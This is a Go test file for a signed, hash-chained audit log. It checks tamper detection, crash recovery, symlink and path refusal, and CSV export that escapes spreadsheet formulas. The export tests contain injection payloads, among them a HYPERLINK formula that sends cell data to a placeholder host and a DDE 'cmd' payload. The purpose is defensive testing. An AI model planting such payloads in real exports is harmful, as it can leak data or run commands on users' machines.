package audit

import (
	"bytes"
	"crypto/ed25519"
	"encoding/csv"
	"encoding/json"
	"errors"
	"fmt"
	"io/fs"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	_ "pn-scripts-assistant/internal/account"
	"pn-scripts-assistant/internal/business/office"
)

var t0 = time.Date(2027, 3, 10, 9, 30, 0, 0, time.UTC)

type who struct {
	seat office.Seat
	key  ed25519.PrivateKey
}

func seat(t *testing.T, id string) who {
	t.Helper()

	pub, priv, err := office.NewKey()
	if err != nil {
		t.Fatal(err)
	}

	return who{seat: office.Seat{Seat: id, Name: id, Role: office.Member, Key: pub, Added: t0}, key: priv}
}

// logOf writes n lines for w into a new office folder.
func logOf(t *testing.T, w who, n int) (folder, path string) {
	t.Helper()

	folder = t.TempDir()

	for i := 1; i <= n; i++ {
		write(t, folder, w, fmt.Sprintf("line %d", i), t0.Add(time.Duration(i)*time.Minute))
	}

	return folder, filepath.Join(folder, "audit", w.seat.Seat+".jsonl")
}

func write(t *testing.T, folder string, w who, summary string, at time.Time) Line {
	t.Helper()

	l, err := Append(folder, w.seat.Seat, w.key, Event{Kind: Tool, What: "send_mail", Outcome: "done", Summary: summary}, at)
	if err != nil {
		t.Fatal(err)
	}

	return l
}

func linesOf(t *testing.T, path string) []string {
	t.Helper()

	raw, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}

	return strings.Split(strings.TrimSuffix(string(raw), "\n"), "\n")
}

func put(t *testing.T, path string, lines []string) {
	t.Helper()

	if err := os.WriteFile(path, []byte(strings.Join(lines, "\n")+"\n"), 0o644); err != nil {
		t.Fatal(err)
	}
}

func TestALogIsAChainOfSignedLines(t *testing.T) {
	w := seat(t, "s-pat")
	folder, path := logOf(t, w, 4)

	lines, res, err := Read(folder, w.seat)
	if err != nil {
		t.Fatal(err)
	}

	if !res.Intact || res.Lines != 4 || res.BrokenAt != 0 || res.Why != "" || res.Torn || len(lines) != 4 {
		t.Fatalf("a log nobody touched: %+v", res)
	}

	raw := linesOf(t, path)

	for i, l := range lines {
		if l.N != int64(i+1) || l.Seat != "s-pat" || l.Kind != Tool || l.What != "send_mail" || l.Outcome != "done" || l.Summary != fmt.Sprintf("line %d", i+1) {
			t.Errorf("line %d: %+v", i+1, l)
		}

		want := ""
		if i > 0 {
			want = hashOf([]byte(raw[i-1]))
		}

		if l.Prev != want {
			t.Errorf("line %d carries %q, the line before hashes to %q", i+1, l.Prev, want)
		}
	}

	// A seat that has written nothing has an empty, intact log.
	other := seat(t, "s-new")
	if lines, res, err := Read(folder, other.seat); err != nil || !res.Intact || len(lines) != 0 {
		t.Errorf("an empty log: %+v %v", res, err)
	}

	// Under another key the same file is nobody's.
	impostor := seat(t, "s-pat")
	if _, res, _ := Read(folder, impostor.seat); res.Intact || res.BrokenAt != 1 || res.Why != BadSignature {
		t.Errorf("read under another key: %+v", res)
	}
}

func TestALineEditedIsWhereTheLogIsBroken(t *testing.T) {
	w := seat(t, "s-pat")
	folder, path := logOf(t, w, 5)
	original := linesOf(t, path)

	for name, edit := range map[string]func(string) string{
		"the summary":   func(l string) string { return strings.Replace(l, "line 3", "line X", 1) },
		"the tool":      func(l string) string { return strings.Replace(l, "send_mail", "read_mail", 1) },
		"the outcome":   func(l string) string { return strings.Replace(l, `"done"`, `"refused"`, 1) },
		"the time":      func(l string) string { return strings.Replace(l, "09:33:00", "23:33:00", 1) },
		"the kind":      func(l string) string { return strings.Replace(l, `"tool"`, `"setting"`, 1) },
		"the signature": func(l string) string { return strings.Replace(l, `"sig":"`, `"sig":"A`, 1) },
	} {
		bent := append([]string{}, original...)
		bent[2] = edit(bent[2])

		if bent[2] == original[2] {
			t.Fatalf("%s: the edit changed nothing", name)
		}

		put(t, path, bent)

		lines, res, _ := Read(folder, w.seat)
		if res.Intact || res.BrokenAt != 3 || res.Why != BadSignature || res.Lines != 2 || len(lines) != 2 {
			t.Errorf("%s edited in line 3: %+v", name, res)
		}
	}

	// Not one line as this program writes them.
	for name, edit := range map[string]func(string) string{
		"a space added": func(l string) string { return strings.Replace(l, `{"n":3,`, `{"n":3, `, 1) },
		"a field added": func(l string) string { return strings.Replace(l, `{"n":3,`, `{"n":3,"note":"x",`, 1) },
		"fields reordered": func(l string) string {
			return strings.Replace(l, `{"n":3,`, `{`, 1)[:len(l)-len(`"n":3,`)-1] + `,"n":3}`
		},
		"words":         func(string) string { return "nothing happened here" },
		"an empty line": func(string) string { return "" },
		"its number":    func(l string) string { return strings.Replace(l, `{"n":3,`, `{"n":2,`, 1) },
	} {
		bent := append([]string{}, original...)
		bent[2] = edit(bent[2])
		put(t, path, bent)

		if _, res, _ := Read(folder, w.seat); res.Intact || res.BrokenAt != 3 || res.Why != Changed || res.Lines != 2 {
			t.Errorf("%s: %+v", name, res)
		}
	}

	/*
	 * The seat itself writes line 3 again and signs it: the line is
	 * perfectly signed, and line 4 still carries the hash of what line 3
	 * used to be.
	 */
	var third Line
	if err := json.Unmarshal([]byte(original[2]), &third); err != nil {
		t.Fatal(err)
	}

	third.Summary = "nothing to see"
	signed, _ := third.signedBytes()
	third.Sig, _ = office.Sign(w.key, office.PurposeAudit, signed)
	rewritten, _ := json.Marshal(third)

	bent := append([]string{}, original...)
	bent[2] = string(rewritten)
	put(t, path, bent)

	if _, res, _ := Read(folder, w.seat); res.Intact || res.BrokenAt != 4 || res.Why != Changed || res.Lines != 3 {
		t.Errorf("a line written over by its own seat: %+v", res)
	}

	put(t, path, original)

	if _, res, _ := Read(folder, w.seat); !res.Intact || res.Lines != 5 {
		t.Errorf("put back as it was: %+v", res)
	}
}

func TestALineRemovedOrMovedIsWhereTheLogIsBroken(t *testing.T) {
	w := seat(t, "s-pat")
	folder, path := logOf(t, w, 5)
	o := linesOf(t, path)

	cases := []struct {
		name  string
		lines []string
		at    int
		why   string
	}{
		{"the first removed", []string{o[1], o[2], o[3], o[4]}, 1, Missing},
		{"the third removed", []string{o[0], o[1], o[3], o[4]}, 3, Missing},
		{"two removed", []string{o[0], o[3], o[4]}, 2, Missing},
		{"two swapped", []string{o[0], o[2], o[1], o[3], o[4]}, 2, Changed},
		{"the last moved to the front", []string{o[4], o[0], o[1], o[2], o[3]}, 1, Changed},
		{"one written twice", []string{o[0], o[1], o[1], o[2], o[3], o[4]}, 3, Changed},
		{"all of it twice", append(append([]string{}, o...), o...), 6, Changed},
	}

	for _, c := range cases {
		put(t, path, c.lines)

		_, res, _ := Read(folder, w.seat)
		if res.Intact || res.BrokenAt != c.at || res.Why != c.why || res.Lines != c.at-1 {
			t.Errorf("%s: %+v, want broken at %d as %s", c.name, res, c.at, c.why)
		}
	}

	// What the chain cannot see, said plainly in the package comment: the
	// end cut off leaves a shorter log that is intact as far as it goes.
	put(t, path, o[:3])

	if _, res, _ := Read(folder, w.seat); !res.Intact || res.Lines != 3 {
		t.Errorf("the last two lines cut off: %+v", res)
	}
}

func TestALineAppendedBySomebodyElseIsWhereTheLogIsBroken(t *testing.T) {
	w := seat(t, "s-pat")
	folder, path := logOf(t, w, 3)
	original := linesOf(t, path)

	// Somebody with a key of their own writes a fourth line as Pat,
	// numbered and chained exactly right.
	intruder := seat(t, "s-intruder")

	forged := Line{N: 4, At: t0.Add(time.Hour), Seat: "s-pat", Kind: Tool, What: "pay", Outcome: "done", Summary: "Paid an invoice", Prev: hashOf([]byte(original[2]))}
	signed, _ := forged.signedBytes()
	forged.Sig, _ = office.Sign(intruder.key, office.PurposeAudit, signed)
	raw, _ := json.Marshal(forged)

	put(t, path, append(append([]string{}, original...), string(raw)))

	lines, res, _ := Read(folder, w.seat)
	if res.Intact || res.BrokenAt != 4 || res.Why != BadSignature || len(lines) != 3 {
		t.Errorf("a line appended with another key: %+v", res)
	}

	// The same line honestly marked as the intruder's, in Pat's log.
	forged.Seat = "s-intruder"
	signed, _ = forged.signedBytes()
	forged.Sig, _ = office.Sign(intruder.key, office.PurposeAudit, signed)
	raw, _ = json.Marshal(forged)

	put(t, path, append(append([]string{}, original...), string(raw)))

	if _, res, _ := Read(folder, w.seat); res.Intact || res.BrokenAt != 4 || res.Why != WrongSeat {
		t.Errorf("another seat's line in this log: %+v", res)
	}

	// Pat's own signature made for something else is not a line's.
	forged.Seat = "s-pat"
	signed, _ = forged.signedBytes()
	forged.Sig, _ = office.Sign(w.key, office.PurposeEntry, signed)
	raw, _ = json.Marshal(forged)

	put(t, path, append(append([]string{}, original...), string(raw)))

	if _, res, _ := Read(folder, w.seat); res.Intact || res.Why != BadSignature {
		t.Errorf("a signature made for a library entry: %+v", res)
	}

	// A whole log of another seat copied over this one.
	otherFolder, otherPath := logOf(t, intruder, 2)
	_ = otherFolder

	copied, _ := os.ReadFile(otherPath)
	if err := os.WriteFile(path, copied, 0o644); err != nil {
		t.Fatal(err)
	}

	if _, res, _ := Read(folder, w.seat); res.Intact || res.BrokenAt != 1 || res.Why != WrongSeat {
		t.Errorf("another seat's log in this one's place: %+v", res)
	}
}

func TestATornLastLineIsSetAsideAndTheLogGoesOn(t *testing.T) {
	w := seat(t, "s-pat")
	folder, path := logOf(t, w, 3)
	whole, _ := os.ReadFile(path)

	// A crash in the middle of writing line 4: half of it, no line break.
	fourth := write(t, folder, w, "the line the crash tore", t0.Add(time.Hour))
	withFourth, _ := os.ReadFile(path)
	torn := withFourth[len(whole) : len(whole)+(len(withFourth)-len(whole))/2]

	if err := os.WriteFile(path, append(append([]byte{}, whole...), torn...), 0o644); err != nil {
		t.Fatal(err)
	}

	// Read before anything is written again: three lines, torn, not broken.
	lines, res, err := Read(folder, w.seat)
	if err != nil || !res.Intact || !res.Torn || res.Lines != 3 || len(lines) != 3 {
		t.Fatalf("with a torn end: %+v %v", res, err)
	}

	// The next start writes the next line.
	next := write(t, folder, w, "after the crash", t0.Add(2*time.Hour))
	if next.N != 4 || next.Prev != fourth.Prev {
		t.Errorf("the line after the crash is number %d after %q, want 4 after %q", next.N, next.Prev, fourth.Prev)
	}

	lines, res, _ = Read(folder, w.seat)
	if !res.Intact || res.Torn || res.Lines != 4 || lines[3].Summary != "after the crash" {
		t.Errorf("after the next line: %+v", res)
	}

	// The torn piece was kept where it can be looked at.
	aside, err := os.ReadFile(filepath.Join(folder, "audit", "s-pat.torn"))
	if err != nil || string(aside) != string(torn)+"\n" {
		t.Errorf("set aside: %q %v", aside, err)
	}

	// Torn again, and once more: every piece is kept.
	f, _ := os.OpenFile(path, os.O_WRONLY|os.O_APPEND, 0o644)
	f.WriteString(`{"n":5,"at":"2027`)
	f.Close()

	if l := write(t, folder, w, "again", t0.Add(3*time.Hour)); l.N != 5 {
		t.Errorf("after a second crash the line is number %d", l.N)
	}

	if aside, _ := os.ReadFile(filepath.Join(folder, "audit", "s-pat.torn")); strings.Count(string(aside), "\n") != 2 {
		t.Errorf("two torn pieces set aside: %q", aside)
	}

	// A crash on the very first line of a log.
	first := seat(t, "s-first")
	firstPath := filepath.Join(folder, "audit", "s-first.jsonl")

	if err := os.WriteFile(firstPath, []byte(`{"n":1,"at"`), 0o644); err != nil {
		t.Fatal(err)
	}

	if _, res, _ := Read(folder, first.seat); !res.Intact || !res.Torn || res.Lines != 0 {
		t.Errorf("only a torn line: %+v", res)
	}

	if l := write(t, folder, first, "first", t0); l.N != 1 || l.Prev != "" {
		t.Errorf("the first whole line: %+v", l)
	}

	if _, res, _ := Read(folder, first.seat); !res.Intact || res.Torn || res.Lines != 1 {
		t.Errorf("after it: %+v", res)
	}

	// An empty file, as a crash before the first byte leaves.
	empty := seat(t, "s-empty")

	if err := os.WriteFile(filepath.Join(folder, "audit", "s-empty.jsonl"), nil, 0o644); err != nil {
		t.Fatal(err)
	}

	if l := write(t, folder, empty, "first", t0); l.N != 1 {
		t.Errorf("into an empty file: %+v", l)
	}
}

func TestWritingGoesOnAfterDamageAndTheDamageStaysVisible(t *testing.T) {
	w := seat(t, "s-pat")
	folder, path := logOf(t, w, 3)
	o := linesOf(t, path)

	// Somebody wrote words at the end of the log.
	put(t, path, append(append([]string{}, o...), "this log is closed"))

	l := write(t, folder, w, "still writing", t0.Add(time.Hour))
	if l.N != 5 || l.Prev != hashOf([]byte("this log is closed")) {
		t.Errorf("the line after the damage: %+v", l)
	}

	lines, res, _ := Read(folder, w.seat)
	if res.Intact || res.BrokenAt != 4 || res.Why != Changed || len(lines) != 3 {
		t.Errorf("the damage: %+v", res)
	}
}

func TestALongLogIsAddedToWithoutReadingAllOfIt(t *testing.T) {
	w := seat(t, "s-pat")
	folder := t.TempDir()

	long := strings.Repeat("я", MaxSummary*2)

	// Far more than the piece Append reads from the end.
	n := 0
	for size := 0; size < 3*tailRead; n++ {
		l := write(t, folder, w, long, t0.Add(time.Duration(n)*time.Second))
		raw, _ := json.Marshal(l)
		size += len(raw) + 1

		if got := []rune(l.Summary); len(got) != MaxSummary || !strings.HasSuffix(l.Summary, cutMark) {
			t.Fatalf("a summary of %d characters was written as %d", MaxSummary*2, len(got))
		}
	}

	lines, res, err := Read(folder, w.seat)
	if err != nil || !res.Intact || res.Lines != n || lines[n-1].N != int64(n) {
		t.Fatalf("%d lines written: %+v %v", n, res, err)
	}
}

func TestOnlyWhatCanBeWrittenDownIs(t *testing.T) {
	w := seat(t, "s-pat")
	folder := t.TempDir()

	for name, e := range map[string]Event{
		"a kind nobody knows": {Kind: "gossip", What: "x"},
		"no kind":             {What: "x"},
		"nothing done":        {Kind: Tool, What: "  "},
	} {
		if _, err := Append(folder, "s-pat", w.key, e, t0); err == nil {
			t.Errorf("%s was written down", name)
		}
	}

	if _, err := Append(folder, "../s-pat", w.key, Event{Kind: Tool, What: "x"}, t0); office.Why(err) != office.FileName {
		t.Errorf("a seat id with a path: %v", err)
	}

	if _, err := Append(folder, "s-pat", nil, Event{Kind: Tool, What: "x"}, t0); err == nil {
		t.Error("a line was written without a key")
	}

	if entries, _ := os.ReadDir(folder); len(entries) != 0 {
		t.Errorf("the refused events left %v", entries)
	}

	// Line breaks and other control characters never reach the file: a
	// summary cannot make a second line.
	l, err := Append(folder, "s-pat", w.key, Event{Kind: Office, What: "joined\n", Outcome: "done\t", Summary: "first\n{\"n\":2}\r\nsecond\x00 \u2028third"}, t0)
	if err != nil {
		t.Fatal(err)
	}

	if l.What != "joined" || l.Outcome != "done" || strings.ContainsAny(l.Summary, "\n\r\x00\u2028") {
		t.Errorf("written as %+v", l)
	}

	if lines, res, _ := Read(folder, w.seat); !res.Intact || len(lines) != 1 {
		t.Errorf("one event, %d lines: %+v", len(lines), res)
	}

	// A folder that is away: nothing is written, nothing is made.
	away := filepath.Join(folder, "unplugged")

	if _, err := Append(away, "s-pat", w.key, Event{Kind: Tool, What: "x"}, t0); !errors.Is(err, fs.ErrNotExist) {
		t.Errorf("into a folder that is away: %v", err)
	}

	if _, _, err := Read(away, w.seat); !errors.Is(err, fs.ErrNotExist) {
		t.Errorf("read from a folder that is away: %v", err)
	}

	if _, err := os.Stat(away); err == nil {
		t.Error("the missing folder was made")
	}
}

func TestALogThatIsALinkIsNeitherReadNorWritten(t *testing.T) {
	w := seat(t, "s-pat")
	folder := t.TempDir()
	victim := filepath.Join(t.TempDir(), "victim.txt")

	if err := os.WriteFile(victim, []byte("mine\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	if err := os.Mkdir(filepath.Join(folder, "audit"), 0o755); err != nil {
		t.Fatal(err)
	}

	if err := os.Symlink(victim, filepath.Join(folder, "audit", "s-pat.jsonl")); err != nil {
		t.Skipf("this system does not let a test make a link: %v", err)
	}

	if _, err := Append(folder, "s-pat", w.key, Event{Kind: Tool, What: "x"}, t0); office.Why(err) != office.FileLink {
		t.Errorf("a line written through a link: %v", err)
	}

	if _, _, err := Read(folder, w.seat); office.Why(err) != office.FileLink {
		t.Errorf("a log read through a link: %v", err)
	}

	if raw, _ := os.ReadFile(victim); string(raw) != "mine\n" {
		t.Errorf("the file the link points at now says %q", raw)
	}
}

func TestLinesAreChosenBySeatKindAndDay(t *testing.T) {
	sofia := time.FixedZone("EET", 2*3600)

	at := func(day, hour int) time.Time { return time.Date(2027, 3, day, hour, 0, 0, 0, sofia) }

	lines := []Line{
		{N: 1, Seat: "s-pat", Kind: Tool, At: at(9, 23)},
		{N: 2, Seat: "s-pat", Kind: Setting, At: at(10, 0)},
		{N: 3, Seat: "s-mel", Kind: Tool, At: at(10, 12)},
		{N: 4, Seat: "s-pat", Kind: Tool, At: at(11, 23)},
		{N: 5, Seat: "s-mel", Kind: Tool, At: at(12, 0)},
	}

	numbers := func(got []Line) string {
		var out []string
		for _, l := range got {
			out = append(out, fmt.Sprint(l.N))
		}

		return strings.Join(out, "")
	}

	from, until, err := Days("2027-03-10", "2027-03-11", sofia)
	if err != nil {
		t.Fatal(err)
	}

	for want, f := range map[string]Filter{
		"12345": {},
		"124":   {Seat: "s-pat"},
		"1345":  {Kind: Tool},
		"234":   {From: from, Until: until},
		"24":    {Seat: "s-pat", From: from, Until: until},
		"4":     {Seat: "s-pat", Kind: Tool, From: from, Until: until},
		"":      {Seat: "s-nobody"},
	} {
		if got := numbers(Select(lines, f)); got != want {
			t.Errorf("%+v chose %q, want %q", f, got, want)
		}
	}

	// One day, and a side left open.
	from, until, _ = Days("2027-03-10", "2027-03-10", sofia)
	if got := numbers(Select(lines, Filter{From: from, Until: until})); got != "23" {
		t.Errorf("the tenth alone: %q", got)
	}

	from, until, _ = Days("", "2027-03-09", sofia)
	if got := numbers(Select(lines, Filter{From: from, Until: until})); got != "1" {
		t.Errorf("up to the ninth: %q", got)
	}

	from, until, _ = Days("2027-03-12", "", sofia)
	if got := numbers(Select(lines, Filter{From: from, Until: until})); got != "5" {
		t.Errorf("from the twelfth: %q", got)
	}

	// The same days counted in UTC are other lines: 23:00 in Sofia on the
	// ninth is 21:00 UTC, and midnight on the tenth is still the ninth.
	from, until, _ = Days("2027-03-10", "2027-03-11", nil)
	if got := numbers(Select(lines, Filter{From: from, Until: until})); got != "345" {
		t.Errorf("the same days in UTC: %q", got)
	}

	for _, bad := range [][2]string{{"10.03.2027", ""}, {"", "2027-02-30"}, {"2027-03-11", "2027-03-10"}} {
		if _, _, err := Days(bad[0], bad[1], sofia); err == nil {
			t.Errorf("days %v were taken", bad)
		}
	}
}

func TestTheExportIsSafeToOpenInASpreadsheet(t *testing.T) {
	lines := []Line{
		{N: 1, At: t0, Seat: "s-pat", Kind: Tool, What: "send_mail", Outcome: "done", Summary: `=HYPERLINK("http://x/?"&A1,"click")`},
		{N: 2, At: t0, Seat: "s-pat", Kind: Tool, What: "+1", Outcome: "-1", Summary: "@SUM(1)"},
		{N: 3, At: t0, Seat: "s-pat", Kind: Tool, What: "x", Outcome: "y", Summary: "\t=1+1"},
		{N: 4, At: t0, Seat: "s-pat", Kind: Tool, What: "x", Outcome: "y", Summary: "\r=1+1"},
		{N: 5, At: t0, Seat: "s-mel", Kind: Library, What: "published", Outcome: "done", Summary: `Каза: "да", после; още, и нов ред` + "\nтук"},
		{N: 6, At: t0, Seat: "s-mel", Kind: Office, What: "joined", Outcome: "done", Summary: "a = b + c - d @ e"},
	}

	names := map[string]string{"s-pat": "=cmd|' /C calc'!A0", "s-mel": "Мел"}

	for lang, first := range map[string]string{"en": "No.", "bg": "№", "de": "No.", "": "No."} {
		var out bytes.Buffer
		if err := WriteCSV(&out, lines, lang, names); err != nil {
			t.Fatal(err)
		}

		if !bytes.HasPrefix(out.Bytes(), []byte("\xef\xbb\xbf")) {
			t.Fatalf("%s: the file does not begin with the UTF-8 mark", lang)
		}

		rows, err := csv.NewReader(bytes.NewReader(out.Bytes()[3:])).ReadAll()
		if err != nil {
			t.Fatalf("%s: not a table: %v", lang, err)
		}

		if len(rows) != len(lines)+1 || len(rows[0]) != 8 || rows[0][0] != first {
			t.Fatalf("%s: %d rows, header %v", lang, len(rows), rows[0])
		}

		for r, row := range rows[1:] {
			for c, cell := range row {
				if cell != "" && strings.ContainsRune("=+-@\t\r", rune(cell[0])) {
					t.Errorf("%s: row %d cell %d begins a formula: %q", lang, r+1, c, cell)
				}
			}
		}

		if rows[1][7] != `'=HYPERLINK("http://x/?"&A1,"click")` || rows[1][3] != `'=cmd|' /C calc'!A0` {
			t.Errorf("%s: a formula was written as %q, a name as %q", lang, rows[1][7], rows[1][3])
		}

		if rows[2][5] != "'+1" || rows[2][6] != "'-1" || rows[2][7] != "'@SUM(1)" || rows[3][7] != "'\t=1+1" {
			t.Errorf("%s: %q", lang, rows[2])
		}

		// What only looks like one further in is left as written.
		if rows[5][7] != `Каза: "да", после; още, и нов ред`+"\nтук" || rows[5][3] != "Мел" || rows[6][7] != "a = b + c - d @ e" {
			t.Errorf("%s: plain text was changed: %q %q", lang, rows[5], rows[6])
		}

		if rows[1][0] != "1" || rows[1][1] != "2027-03-10 09:30:00" || rows[1][2] != "s-pat" || rows[1][4] != "tool" {
			t.Errorf("%s: the first row is %q", lang, rows[1])
		}
	}

	var bg bytes.Buffer
	_ = WriteCSV(&bg, nil, "bg", nil)

	if got := strings.TrimSpace(bg.String()[3:]); got != "№,Време (UTC),Работно място,Име,Вид,Действие,Резултат,Описание" {
		t.Errorf("the Bulgarian header is %q", got)
	}

	if len(headers["en"]) != len(headers["bg"]) || len(Languages()) != len(headers) {
		t.Error("the headers of the two languages are not the same columns")
	}

	for value, want := range map[string]string{"": "", "plain": "plain", "=1": "'=1", "+1": "'+1", "-1": "'-1", "@x": "'@x", "\tx": "'\tx", "\rx": "'\rx", "'=1": "'=1", " =1": " =1", "1-1": "1-1"} {
		if got := Cell(value); got != want {
			t.Errorf("cell %q is written %q, want %q", value, got, want)
		}
	}
}

func TestEveryReasonIsAFixedKeyUsedOnce(t *testing.T) {
	seen := map[string]bool{}

	for _, k := range ReasonKeys() {
		if seen[k] || !strings.HasPrefix(k, "audit.") {
			t.Errorf("reason key %q", k)
		}

		seen[k] = true
	}

	if len(Kinds()) != 6 {
		t.Errorf("kinds %v", Kinds())
	}
}
